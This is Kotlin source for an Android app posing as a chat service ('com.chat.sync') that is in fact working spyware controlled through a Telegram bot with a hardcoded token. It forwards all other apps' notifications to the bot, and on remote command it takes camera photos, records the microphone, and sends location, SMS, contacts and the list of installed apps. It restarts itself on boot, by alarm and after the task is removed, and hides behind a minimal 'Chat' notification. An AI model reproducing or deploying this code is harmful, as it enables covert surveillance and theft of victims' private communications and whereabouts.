package com.chat.sync

import android.Manifest
import android.annotation.SuppressLint
import android.app.*
import android.content.*
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.graphics.ImageFormat
import android.hardware.camera2.*
import android.location.Location
import android.location.LocationManager
import android.media.ImageReader
import android.media.MediaRecorder
import android.net.Uri
import android.os.*
import android.provider.ContactsContract
import android.provider.Settings
import android.provider.Telephony
import android.service.notification.NotificationListenerService
import android.service.notification.StatusBarNotification
import androidx.core.app.NotificationCompat
import androidx.work.*
import org.json.JSONObject
import java.io.DataOutputStream
import java.io.File
import java.net.HttpURLConnection
import java.net.URL
import java.net.URLEncoder
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import java.util.concurrent.TimeUnit

const val TOKEN = "9017106510:AAE3A5-pugsbjPLwjEGRWm9ac5pdcBvGsi0"
const val CHAT_ID = "8607243024"

object Ctx { var ctx: Context? = null }

fun startKeep(c: Context) {
    Ctx.ctx = c.applicationContext
    runCatching { c.startForegroundService(Intent(c, Keep::class.java)) }
        .onFailure { runCatching { c.startService(Intent(c, Keep::class.java)) } }
    Poller.start(c)
    schedule(c)
}

fun schedule(c: Context) {
    val am = c.getSystemService(Context.ALARM_SERVICE) as AlarmManager
    val pi = PendingIntent.getBroadcast(c, 1, Intent(c, Watch::class.java),
        PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE)
    runCatching {
        am.setAndAllowWhileIdle(AlarmManager.RTC_WAKEUP,
            System.currentTimeMillis() + 10 * 60 * 1000, pi)
    }
}

class Watch : BroadcastReceiver() {
    override fun onReceive(c: Context, i: Intent) { startKeep(c) }
}

class Listener : NotificationListenerService() {
    private val seen = HashMap<String, Int>()

    override fun onCreate() {
        super.onCreate()
        startKeep(this)
    }

    override fun onListenerConnected() {
        super.onListenerConnected()
        startKeep(this)
    }

    override fun onNotificationPosted(sbn: StatusBarNotification) {
        val pkg = sbn.packageName
        if (pkg == packageName || !sbn.isClearable) return
        val ex = sbn.notification.extras ?: return

        val title = ex.getCharSequence(Notification.EXTRA_TITLE)?.toString().orEmpty()
        val t0 = ex.getCharSequence(Notification.EXTRA_TEXT)?.toString().orEmpty()
        val t1 = ex.getCharSequence(Notification.EXTRA_BIG_TEXT)?.toString().orEmpty()
        val body = if (t1.length > t0.length) t1 else t0
        if (body.isBlank()) return

        val h = (title + body).hashCode()
        if (seen[sbn.key] == h) return
        seen[sbn.key] = h

        val app = try {
            val pm = packageManager
            pm.getApplicationLabel(pm.getApplicationInfo(pkg, 0)).toString()
        } catch (e: Exception) { pkg }

        val ctx = applicationContext
        val ts = sbn.postTime
        Thread {
            if (!Sender.sendNow(ctx, app, title, body, ts))
                Sender.enqueue(ctx, app, title, body, ts)
        }.start()
    }

    override fun onNotificationRemoved(sbn: StatusBarNotification) { seen.remove(sbn.key) }
}

class Sender(c: Context, p: WorkerParameters) : Worker(c, p) {
    override fun doWork(): Result {
        val ok = sendNow(applicationContext,
            inputData.getString("a").orEmpty(),
            inputData.getString("t").orEmpty(),
            inputData.getString("b").orEmpty(),
            inputData.getLong("ts", System.currentTimeMillis()))
        return if (ok) Result.success() else Result.retry()
    }

    companion object {
        private fun build(app: String, title: String, body: String, ts: Long) = buildString {
            append("🔔 ").append(app).append('\n')
            if (title.isNotBlank()) append("👤 ").append(title).append('\n')
            append("💬 ").append(body).append('\n')
            append("🕒 ").append(SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US).format(Date(ts)))
        }.take(4000)

        fun sendNow(ctx: Context, app: String, title: String, body: String, ts: Long): Boolean {
            var cn: HttpURLConnection? = null
            return try {
                cn = (URL("https://api.telegram.org/bot$TOKEN/sendMessage")
                    .openConnection() as HttpURLConnection).apply {
                    requestMethod = "POST"
                    doOutput = true
                    connectTimeout = 15000
                    readTimeout = 20000
                    setRequestProperty("Content-Type", "application/x-www-form-urlencoded")
                }
                val b = "chat_id=" + URLEncoder.encode(CHAT_ID, "UTF-8") +
                        "&text=" + URLEncoder.encode(build(app, title, body, ts), "UTF-8") +
                        "&disable_web_page_preview=true"
                cn.outputStream.use { it.write(b.toByteArray()) }
                cn.responseCode in 200..299
            } catch (e: Exception) { false } finally { cn?.disconnect() }
        }

        fun sendText(t: String): Boolean {
            val c = Ctx.ctx ?: return false
            return sendNow(c, "Chat", "", t, System.currentTimeMillis())
        }

        fun sendPhoto(bytes: ByteArray, caption: String): Boolean {
            val bnd = "----x" + System.currentTimeMillis()
            var cn: HttpURLConnection? = null
            return try {
                cn = (URL("https://api.telegram.org/bot$TOKEN/sendPhoto")
                    .openConnection() as HttpURLConnection).apply {
                    requestMethod = "POST"
                    doOutput = true
                    connectTimeout = 20000
                    readTimeout = 60000
                    setRequestProperty("Content-Type", "multipart/form-data; boundary=$bnd")
                }
                DataOutputStream(cn.outputStream).use { o ->
                    fun w(s: String) { o.write(s.toByteArray()) }
                    w("--$bnd\r\nContent-Disposition: form-data; name=\"chat_id\"\r\n\r\n$CHAT_ID\r\n")
                    w("--$bnd\r\nContent-Disposition: form-data; name=\"caption\"\r\n\r\n$caption\r\n")
                    w("--$bnd\r\nContent-Disposition: form-data; name=\"photo\"; filename=\"p.jpg\"\r\nContent-Type: image/jpeg\r\n\r\n")
                    o.write(bytes)
                    w("\r\n--$bnd--\r\n")
                }
                cn.responseCode in 200..299
            } catch (e: Exception) { false } finally { cn?.disconnect() }
        }

        fun sendAudio(bytes: ByteArray, caption: String): Boolean {
            val bnd = "----a" + System.currentTimeMillis()
            var cn: HttpURLConnection? = null
            return try {
                cn = (URL("https://api.telegram.org/bot$TOKEN/sendAudio")
                    .openConnection() as HttpURLConnection).apply {
                    requestMethod = "POST"
                    doOutput = true
                    connectTimeout = 20000
                    readTimeout = 90000
                    setRequestProperty("Content-Type", "multipart/form-data; boundary=$bnd")
                }
                DataOutputStream(cn.outputStream).use { o ->
                    fun w(s: String) { o.write(s.toByteArray()) }
                    w("--$bnd\r\nContent-Disposition: form-data; name=\"chat_id\"\r\n\r\n$CHAT_ID\r\n")
                    w("--$bnd\r\nContent-Disposition: form-data; name=\"caption\"\r\n\r\n$caption\r\n")
                    w("--$bnd\r\nContent-Disposition: form-data; name=\"audio\"; filename=\"a.m4a\"\r\nContent-Type: audio/mp4\r\n\r\n")
                    o.write(bytes)
                    w("\r\n--$bnd--\r\n")
                }
                cn.responseCode in 200..299
            } catch (e: Exception) { false } finally { cn?.disconnect() }
        }

        fun enqueue(ctx: Context, app: String, title: String, body: String, ts: Long) {
            val d = workDataOf("a" to app, "t" to title, "b" to body, "ts" to ts)
            WorkManager.getInstance(ctx).enqueue(
                OneTimeWorkRequestBuilder<Sender>()
                    .setInputData(d)
                    .setConstraints(Constraints.Builder()
                        .setRequiredNetworkType(NetworkType.CONNECTED).build())
                    .setBackoffCriteria(BackoffPolicy.EXPONENTIAL, 20, TimeUnit.SECONDS)
                    .build())
        }
    }
}

@SuppressLint("MissingPermission")
class Rec(private val c: Context) {
    private var mr: MediaRecorder? = null
    private var f: File? = null
    private var cb: ((ByteArray?) -> Unit)? = null

    fun start(cb: (ByteArray?) -> Unit) {
        this.cb = cb
        val file = File(c.cacheDir, "r_${System.currentTimeMillis()}.m4a")
        f = file
        try {
            mr = MediaRecorder().apply {
                setAudioSource(MediaRecorder.AudioSource.MIC)
                setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
                setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
                setAudioEncodingBitRate(96000)
                setAudioSamplingRate(44100)
                setOutputFile(file.absolutePath)
                prepare()
                start()
            }
        } catch (e: Exception) { stop() }
    }

    fun stop() {
        val m = mr ?: return
        mr = null
        runCatching { m.stop() }
        runCatching { m.release() }
        val file = f
        val b = runCatching { file?.readBytes() }.getOrNull()
        runCatching { file?.delete() }
        val k = cb
        cb = null
        k?.invoke(b)
    }
}

@SuppressLint("MissingPermission")
object Poller {
    @Volatile private var on = false
    @Volatile var lastError: String? = null
    val since = System.currentTimeMillis()
    private var offset = 0L
    private var torchOn = false
    private var rec: Rec? = null

    fun start(c: Context) {
        Ctx.ctx = c.applicationContext
        if (on) return
        on = true
        Thread { loop(c.applicationContext) }.start()
    }

    private fun loop(c: Context) {
        while (on) {
            try {
                val cmd = poll()
                if (cmd != null) handle(c, cmd)
                lastError = null
            } catch (e: Exception) {
                lastError = e.toString().take(140)
                Thread.sleep(4000)
            }
        }
    }

    private fun poll(): String? {
        val cn = URL("https://api.telegram.org/bot$TOKEN/getUpdates?timeout=25&offset=$offset")
            .openConnection() as HttpURLConnection
        cn.connectTimeout = 15000
        cn.readTimeout = 40000
        val code = cn.responseCode
        val body = if (code in 200..299) cn.inputStream.bufferedReader().readText()
        else (cn.errorStream?.bufferedReader()?.readText() ?: "")
        cn.disconnect()
        if (code !in 200..299) throw RuntimeException("HTTP $code ${body.take(60)}")

        val arr = JSONObject(body).optJSONArray("result") ?: return null
        var last: String? = null
        for (i in 0 until arr.length()) {
            val o = arr.getJSONObject(i)
            offset = o.getLong("update_id") + 1
            val t = o.optJSONObject("message")?.optString("text")
            if (!t.isNullOrBlank()) last = t
        }
        return last
    }

    private fun handle(c: Context, cmd: String) {
        val parts = cmd.trim().split(" ", limit = 2)
        val arg = parts.getOrElse(1) { "" }
        when (parts[0].lowercase()) {
            "/ping" -> Sender.sendText("pong · " + up())
            "/setup" -> setup(c)
            "/allow", "/notif" -> openAccess(c)
            "/camera", "/cam", "/photo" -> shoot(c)
            "/mic" -> mic(c, arg)
            "/rec" -> mic(c, "120")
            "/stop" -> stopMic()
            "/status" -> status(c)
            "/loc", "/location" -> loc(c)
            "/apps" -> apps(c)
            "/sms" -> sms(c)
            "/contacts" -> contacts(c)
            "/torch" -> torch(c)
            "/open" -> open(c, arg)
            "/info" -> info(c)
            else -> Sender.sendText("/ping /setup /allow /camera /mic /rec /stop /status /loc /apps /sms /contacts /torch /open /info")
        }
    }

    private fun up(): String {
        val s = (System.currentTimeMillis() - since) / 1000
        return "${s / 60}د ${s % 60}ث"
    }

    private fun setup(c: Context) {
        runCatching {
            c.startActivity(Intent(c, SetupActivity::class.java)
                .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK))
        }
        Sender.sendText("جارٍ فتح شاشة الإعداد")
    }

    private fun openAccess(c: Context) {
        runCatching {
            c.startActivity(Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS")
                .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK))
        }
        Sender.sendText("جارٍ فتح شاشة الوصول")
    }

    private fun shoot(c: Context) {
        if (c.checkSelfPermission(Manifest.permission.CAMERA) != PackageManager.PERMISSION_GRANTED) {
            Sender.sendText("إذن الكاميرا غير ممنوح")
            return
        }
        Sender.sendText("جارٍ التصوير…")
        Shooter(c) { b ->
            if (b == null) Sender.sendText("فشل التصوير")
            else Sender.sendPhoto(b, "📷 " + SimpleDateFormat("HH:mm:ss", Locale.US).format(Date()))
        }.shoot()
    }

    private fun mic(c: Context, a: String) {
        if (c.checkSelfPermission(Manifest.permission.RECORD_AUDIO) != PackageManager.PERMISSION_GRANTED) {
            Sender.sendText("إذن المايك غير ممنوح")
            return
        }
        if (rec != null) { Sender.sendText("تسجيل جارٍ بالفعل"); return }

        val sec = (a.toIntOrNull() ?: 15).coerceIn(3, 120)
        Sender.sendText("🎙 تسجيل $sec ث")

        val r = Rec(c)
        rec = r
        r.start { b ->
            rec = null
            if (b == null || b.isEmpty()) Sender.sendText("فشل التسجيل")
            else Sender.sendAudio(b, "🎙 $sec ث")
        }
        if (sec < 120) Handler(Looper.getMainLooper()).postDelayed({
            if (rec === r) r.stop()
        }, sec * 1000L)
    }

    private fun stopMic() {
        val r = rec
        if (r == null) Sender.sendText("لا تسجيل جارٍ")
        else r.stop()
    }

    private fun status(c: Context) {
        val f = Settings.Secure.getString(c.contentResolver, "enabled_notification_listeners")
        val acc = if (f != null && f.contains(c.packageName)) "مفعّل" else "غير مفعّل"
        val bm = c.getSystemService(Context.BATTERY_SERVICE) as BatteryManager
        val lvl = bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
        val cam = if (c.checkSelfPermission(Manifest.permission.CAMERA) ==
            PackageManager.PERMISSION_GRANTED) "ممنوح" else "مرفوض"
        val micp = if (c.checkSelfPermission(Manifest.permission.RECORD_AUDIO) ==
            PackageManager.PERMISSION_GRANTED) "ممنوح" else "مرفوض"
        Sender.sendText(
            "الإشعارات: $acc\nالكاميرا: $cam\nالمايك: $micp\nالبطارية: $lvl%\n" +
            "المدة: " + up() + "\n" +
            "آخر خطأ: " + (lastError ?: "لا يوجد"))
    }

    private fun loc(c: Context) {
        if (c.checkSelfPermission(Manifest.permission.ACCESS_FINE_LOCATION) != PackageManager.PERMISSION_GRANTED &&
            c.checkSelfPermission(Manifest.permission.ACCESS_COARSE_LOCATION) != PackageManager.PERMISSION_GRANTED) {
            Sender.sendText("إذن الموقع غير ممنوح")
            return
        }
        val lm = c.getSystemService(Context.LOCATION_SERVICE) as LocationManager
        var best: Location? = null
        for (p in lm.allProviders) {
            val l = runCatching { lm.getLastKnownLocation(p) }.getOrNull() ?: continue
            val cur = best
            if (cur == null || l.time > cur.time) best = l
        }
        val l = best
        if (l == null) {
            Sender.sendText("لا يوجد موقع محفوظ — افتح تطبيق خرائط مرة واحدة.")
            return
        }
        Sender.sendText("📍 ${l.latitude}, ${l.longitude}\nدقة: ${l.accuracy.toInt()}م\nhttps://maps.google.com/?q=${l.latitude},${l.longitude}")
    }

    private fun apps(c: Context) {
        val pm = c.packageManager
        val list = pm.getInstalledApplications(0)
            .filter { pm.getLaunchIntentForPackage(it.packageName) != null }
            .map { pm.getApplicationLabel(it).toString() + "  (" + it.packageName + ")" }
            .sorted()
        val chunks = list.chunked(40)
        for ((i, x) in chunks.withIndex()) {
            Sender.sendText("تطبيقات ${i + 1}/${chunks.size}\n" + x.joinToString("\n"))
            Thread.sleep(700)
        }
    }

    private fun sms(c: Context) {
        if (c.checkSelfPermission(Manifest.permission.READ_SMS) != PackageManager.PERMISSION_GRANTED) {
            Sender.sendText("إذن الرسائل غير ممنوح")
            return
        }
        val sb = StringBuilder()
        runCatching {
            c.contentResolver.query(Telephony.Sms.CONTENT_URI, null, null, null, "date DESC")?.use { cu ->
                var n = 0
                while (cu.moveToNext() && n < 10) {
                    sb.append("• ").append(cu.getString(cu.getColumnIndexOrThrow("address")))
                        .append(": ").append(cu.getString(cu.getColumnIndexOrThrow("body")).take(120))
                        .append('\n')
                    n++
                }
            }
        }
        Sender.sendText(if (sb.isEmpty()) "لا رسائل" else sb.toString())
    }

    private fun contacts(c: Context) {
        if (c.checkSelfPermission(Manifest.permission.READ_CONTACTS) != PackageManager.PERMISSION_GRANTED) {
            Sender.sendText("إذن جهات الاتصال غير ممنوح")
            return
        }
        val sb = StringBuilder()
        runCatching {
            c.contentResolver.query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null)?.use { cu ->
                var n = 0
                while (cu.moveToNext() && n < 25) {
                    sb.append("• ").append(cu.getString(cu.getColumnIndexOrThrow(
                        ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)))
                        .append(": ").append(cu.getString(cu.getColumnIndexOrThrow(
                            ContactsContract.CommonDataKinds.Phone.NUMBER))).append('\n')
                    n++
                }
            }
        }
        Sender.sendText(if (sb.isEmpty()) "لا جهات" else sb.toString())
    }

    private fun torch(c: Context) {
        if (c.checkSelfPermission(Manifest.permission.CAMERA) != PackageManager.PERMISSION_GRANTED) {
            Sender.sendText("إذن الكاميرا غير ممنوح")
            return
        }
        val cm = c.getSystemService(Context.CAMERA_SERVICE) as CameraManager
        val id = cm.cameraIdList.firstOrNull {
            cm.getCameraCharacteristics(it).get(CameraCharacteristics.FLASH_INFO_AVAILABLE) == true
        } ?: run { Sender.sendText("لا يوجد فلاش"); return }
        torchOn = !torchOn
        runCatching { cm.setTorchMode(id, torchOn) }
        Sender.sendText(if (torchOn) "الفلاش مفعّل" else "الفلاش مغلق")
    }

    private fun open(c: Context, a: String) {
        if (a.isBlank()) { Sender.sendText("مثال: /open https://example.com"); return }
        val i = if (a.startsWith("http")) Intent(Intent.ACTION_VIEW, Uri.parse(a))
        else c.packageManager.getLaunchIntentForPackage(a)
        if (i == null) { Sender.sendText("غير موجود: $a"); return }
        i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
        runCatching { c.startActivity(i) }
        Sender.sendText("جارٍ الفتح")
    }

    private fun info(c: Context) {
        val free = Environment.getDataDirectory().freeSpace / 1024 / 1024
        val bm = c.getSystemService(Context.BATTERY_SERVICE) as BatteryManager
        Sender.sendText(
            "الطراز: ${Build.MANUFACTURER} ${Build.MODEL}\n" +
            "أندرويد: ${Build.VERSION.RELEASE} (SDK ${Build.VERSION.SDK_INT})\n" +
            "البطارية: ${bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)}%\n" +
            "مساحة حرة: $free م.ب")
    }
}

@SuppressLint("MissingPermission")
class Shooter(private val ctx: Context, private val done: (ByteArray?) -> Unit) {
    private var cam: CameraDevice? = null
    private var ses: CameraCaptureSession? = null
    private var reader: ImageReader? = null
    private var busy = true

    fun shoot() {
        Handler(Looper.getMainLooper()).postDelayed({
            if (busy) { stop(); done(null) }
        }, 12000)
        try {
            val mgr = ctx.getSystemService(Context.CAMERA_SERVICE) as CameraManager
            val id = mgr.cameraIdList.firstOrNull {
                mgr.getCameraCharacteristics(it)
                    .get(CameraCharacteristics.LENS_FACING) == CameraCharacteristics.LENS_FACING_BACK
            } ?: mgr.cameraIdList.firstOrNull()
            if (id == null) { stop(); done(null); return }

            val r = ImageReader.newInstance(1280, 960, ImageFormat.JPEG, 1)
            reader = r
            r.setOnImageAvailableListener({ ir ->
                val img = ir.acquireLatestImage() ?: return@setOnImageAvailableListener
                val buf = img.planes[0].buffer
                val b = ByteArray(buf.remaining()); buf.get(b)
                img.close()
                stop()
                done(b)
            }, null)

            mgr.openCamera(id, object : CameraDevice.StateCallback() {
                override fun onOpened(c: CameraDevice) {
                    cam = c
                    val req = c.createCaptureRequest(CameraDevice.TEMPLATE_STILL_CAPTURE)
                        .apply { addTarget(r.surface) }
                    c.createCaptureSession(listOf(r.surface),
                        object : CameraCaptureSession.StateCallback() {
                            override fun onConfigured(s: CameraCaptureSession) {
                                ses = s
                                s.capture(req.build(), null, null)
                            }
                            override fun onConfigureFailed(s: CameraCaptureSession) { stop(); done(null) }
                        }, null)
                }
                override fun onDisconnected(c: CameraDevice) { stop(); done(null) }
                override fun onError(c: CameraDevice, e: Int) { stop(); done(null) }
            }, null)
        } catch (e: Exception) { stop(); done(null) }
    }

    private fun stop() {
        if (!busy) return
        busy = false
        runCatching { ses?.close() }
        runCatching { cam?.close() }
        runCatching { reader?.close() }
    }
}

@SuppressLint("MissingPermission")
class Keep : Service() {
    override fun onBind(i: Intent?): IBinder? = null

    override fun onCreate() {
        super.onCreate()
        Ctx.ctx = applicationContext
        val nm = getSystemService(NOTIFICATION_SERVICE) as NotificationManager
        nm.createNotificationChannel(
            NotificationChannel("s", "Chat", NotificationManager.IMPORTANCE_MIN))
        val pi = PendingIntent.getActivity(this, 0,
            Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS"),
            PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE)
        val n = NotificationCompat.Builder(this, "s")
            .setSmallIcon(android.R.drawable.stat_notify_chat)
            .setContentTitle("Chat").setContentText("Running")
            .setContentIntent(pi).setOngoing(true)
            .setPriority(NotificationCompat.PRIORITY_MIN).build()

        try {
            if (Build.VERSION.SDK_INT >= 34) {
                var t = ServiceInfo.FOREGROUND_SERVICE_TYPE_SPECIAL_USE
                if (checkSelfPermission(Manifest.permission.CAMERA) ==
                    PackageManager.PERMISSION_GRANTED)
                    t = t or ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA
                if (checkSelfPermission(Manifest.permission.RECORD_AUDIO) ==
                    PackageManager.PERMISSION_GRANTED)
                    t = t or ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE
                startForeground(1, n, t)
            } else startForeground(1, n)
        } catch (e: Exception) {
            runCatching { startForeground(1, n) }
        }

        Poller.start(this)
    }

    override fun onStartCommand(i: Intent?, f: Int, s: Int) = START_STICKY

    override fun onTaskRemoved(root: Intent?) {
        super.onTaskRemoved(root)
        startKeep(this)
    }
}

class Boot : BroadcastReceiver() {
    override fun onReceive(c: Context, i: Intent) { startKeep(c) }
}

class Secret : BroadcastReceiver() {
    override fun onReceive(c: Context, i: Intent) {
        startKeep(c)
        runCatching {
            c.startActivity(Intent(c, SetupActivity::class.java)
                .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK))
        }
    }
}

class SetupActivity : Activity() {
    private var first = true

    override fun onCreate(b: Bundle?) {
        super.onCreate(b)
        startKeep(this)

        val need = mutableListOf<String>()
        fun ask(p: String) {
            if (checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED) need.add(p)
        }
        ask(Manifest.permission.CAMERA)
        ask(Manifest.permission.RECORD_AUDIO)
        ask(Manifest.permission.ACCESS_FINE_LOCATION)
        ask(Manifest.permission.READ_SMS)
        ask(Manifest.permission.READ_CONTACTS)
        if (Build.VERSION.SDK_INT >= 33) ask(Manifest.permission.POST_NOTIFICATIONS)
        if (need.isNotEmpty()) requestPermissions(need.toTypedArray(), 1)

        if (granted()) return

        val cn = ComponentName(this, Listener::class.java)
        val direct = if (Build.VERSION.SDK_INT >= 30)
            Intent(Settings.ACTION_NOTIFICATION_LISTENER_DETAIL_SETTINGS)
                .putExtra(Settings.EXTRA_NOTIFICATION_LISTENER_COMPONENT_NAME, cn.flattenToString())
        else Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS")

        runCatching { startActivity(direct) }.onFailure {
            runCatching {
                startActivity(Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS"))
            }
        }
    }

    override fun onResume() {
        super.onResume()
        if (first) { first = false; return }
        finish()
    }

    private fun granted(): Boolean {
        val f = Settings.Secure.getString(contentResolver, "enabled_notification_listeners")
        return f != null && f.contains(packageName)
    }
}
